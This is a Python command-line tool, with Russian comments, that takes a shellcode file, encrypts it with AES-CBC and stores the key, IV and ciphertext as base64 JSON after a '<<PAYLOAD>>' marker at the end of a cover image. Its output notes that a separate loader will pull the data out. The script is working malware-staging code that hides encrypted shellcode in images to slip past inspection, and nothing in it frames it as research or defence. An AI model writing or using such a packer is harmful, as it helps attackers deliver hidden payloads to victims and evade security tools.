#!/usr/bin/env python3
import os
import sys
import json
import base64
import argparse
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def main():
    parser = argparse.ArgumentParser(description="Encrypts a bin file and hides it in an image via AES-CBC.")
    parser.add_argument("input_bin", help="Path to the shellcode (.bin) file")
    parser.add_argument("input_img", help="Path to the cover image (png/jpg)")
    parser.add_argument("output_img", help="Path to save the output image")
    args = parser.parse_args()

    # 1. Читаем шеллкод
    if not os.path.exists(args.input_bin):
        print(f"[-] File not found: {args.input_bin}")
        sys.exit(1)
    
    with open(args.input_bin, "rb") as f:
        shellcode = f.read()

    if not shellcode:
        print("[-] Shellcode is empty")
        sys.exit(1)

    # 2. Шифруем AES-CBC
    aes_key = os.urandom(32)
    aes_iv  = os.urandom(16)
    cipher  = AES.new(aes_key, AES.MODE_CBC, aes_iv)
    encrypted = cipher.encrypt(pad(shellcode, AES.block_size))

    # 3. Формируем JSON с ключами и блобом
    payload = {
        "key": base64.b64encode(aes_key).decode('ascii'),
        "iv":  base64.b64encode(aes_iv).decode('ascii'),
        "blob": base64.b64encode(encrypted).decode('ascii')
    }
    
    # Кодируем JSON в Base64, чтобы не было проблем с байтами
    b64_payload = base64.b64encode(json.dumps(payload).encode('utf-8')).decode('ascii')

    # 4. Читаем картинку
    if not os.path.exists(args.input_img):
        print(f"[-] File not found: {args.input_img}")
        sys.exit(1)

    with open(args.input_img, "rb") as f:
        img_data = f.read()

    # 5. Дописываем маркер и наш Base64-блоб в конец картинки
    marker = b"<<PAYLOAD>>"
    output_data = img_data + marker + b64_payload.encode('ascii')

    # 6. Сохраняем результат
    with open(args.output_img, "wb") as f:
        f.write(output_data)

    print(f"[+] Success!")
    print(f"    Shellcode size: {len(shellcode)} bytes")
    print(f"    Encrypted size: {len(encrypted)} bytes")
    print(f"    Payload B64 size: {len(b64_payload)} chars")
    print(f"    Output image: {args.output_img}")
    print(f"\n[!] The loader will extract data starting after the marker: {marker.decode()}")

if __name__ == "__main__":
    main()
